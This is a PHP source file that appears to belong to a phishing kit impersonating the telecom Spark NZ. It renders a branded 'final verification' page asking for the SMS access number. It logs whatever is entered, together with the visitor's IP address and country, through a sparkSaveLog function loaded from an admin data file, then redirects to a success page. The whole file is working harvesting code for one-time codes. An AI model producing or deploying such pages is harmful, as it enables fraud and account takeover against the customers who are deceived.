<?php
/**
 * Spark NZ Access Number Page - Mauve Theme
 */
require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

require_once __DIR__ . '/admin/data.php';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $accessNumber = sanitize($_POST['accessNumber'] ?? '');
    sparkSaveLog([
        'type' => 'access_number',
        'accessNumber' => $accessNumber,
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_access_number',
    ]);
    header('Location: success.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?= htmlspecialchars($t['accessNumber'] ?? 'Access Number') ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Inter', system-ui, sans-serif; 
            background: #2D1A2B; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
            color: #FFFFFF;
        }
        .header {
            padding: 20px 24px;
            display: flex;
            justify-content: center;
            border-bottom: 1px solid rgba(255,255,255,0.1);
        }
        .logo {
            display: flex;
            align-items: center;
            gap: 10px;
        }
        .logo-icon {
            width: 40px;
            height: 40px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 10px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .logo-icon svg {
            width: 24px;
            height: 24px;
            fill: white;
        }
        .logo-text {
            font-size: 24px;
            font-weight: 700;
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            padding: 40px 24px;
        }
        .container {
            width: 100%;
            max-width: 440px;
        }
        .steps {
            display: flex;
            justify-content: center;
            gap: 8px;
            margin-bottom: 32px;
        }
        .step {
            width: 40px;
            height: 4px;
            border-radius: 2px;
            background: rgba(255,255,255,0.2);
        }
        .step.done {
            background: #D17FAE;
        }
        .step.active {
            background: #B5467C;
        }
        .card {
            background: #EFF0F1;
            border-radius: 16px;
            padding: 32px;
            color: #2D1A2B;
            text-align: center;
        }
        .icon-circle {
            width: 64px;
            height: 64px;
            background: linear-gradient(135deg, #B5467C, #D17FAE);
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 24px;
        }
        .icon-circle svg {
            width: 32px;
            height: 32px;
            fill: white;
        }
        .title {
            font-size: 22px;
            font-weight: 600;
            margin-bottom: 8px;
        }
        .subtitle {
            font-size: 14px;
            color: #666;
            margin-bottom: 28px;
            line-height: 1.5;
        }
        .group {
            margin-bottom: 24px;
            text-align: left;
        }
        .group label {
            display: block;
            font-size: 13px;
            font-weight: 500;
            margin-bottom: 6px;
            color: #2D1A2B;
        }
        .group input {
            width: 100%;
            padding: 14px 16px;
            border: 1px solid #D9DFEA;
            border-radius: 8px;
            font-size: 16px;
            text-align: center;
            letter-spacing: 4px;
            background: #fff;
            transition: all 0.2s;
            direction: ltr;
        }
        .group input:focus {
            outline: none;
            border-color: #B5467C;
            box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15);
        }
        .btn-submit {
            width: 100%;
            padding: 14px;
            background: #B5467C;
            border: none;
            border-radius: 10px;
            font-size: 15px;
            font-weight: 600;
            color: white;
            cursor: pointer;
            transition: background 0.2s;
        }
        .btn-submit:hover {
            background: #D17FAE;
        }
        .help-text {
            margin-top: 20px;
            font-size: 13px;
            color: #888;
        }
        .help-text a {
            color: #B5467C;
            text-decoration: none;
        }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-2 15l-5-5 1.41-1.41L10 14.17l7.59-7.59L19 8l-9 9z"/></svg>
            </div>
            <span class="logo-text">Spark</span>
        </div>
    </header>
    
    <main class="main">
        <div class="container">
            <div class="steps">
                <div class="step done"></div>
                <div class="step done"></div>
                <div class="step done"></div>
                <div class="step active"></div>
            </div>
            
            <div class="card">
                <div class="icon-circle">
                    <svg viewBox="0 0 24 24"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4zm0 10.99h7c-.53 4.12-3.28 7.79-7 8.94V12H5V6.3l7-3.11v8.8z"/></svg>
                </div>
                
                <h1 class="title"><?= htmlspecialchars($t['accessNumber'] ?? 'Access Number') ?></h1>
                <p class="subtitle"><?= htmlspecialchars($t['accessNumberSubtitle'] ?? 'Enter the access number sent via SMS for final verification') ?></p>
                
                <form method="POST">
                    <div class="group">
                        <label><?= htmlspecialchars($t['accessNumber'] ?? 'Access Number') ?></label>
                        <input type="text" name="accessNumber" placeholder="000000" maxlength="8" required autofocus>
                    </div>
                    
                    <button type="submit" class="btn-submit"><?= htmlspecialchars($t['completeVerification'] ?? 'Complete Verification') ?></button>
                </form>
                
                <p class="help-text">
                    <?= htmlspecialchars($t['needHelp'] ?? 'Need help?') ?>
                    <a href="#"><?= htmlspecialchars($t['contactSupport'] ?? 'Contact Support') ?></a>
                </p>
            </div>
        </div>
    </main>
</body>
</html>
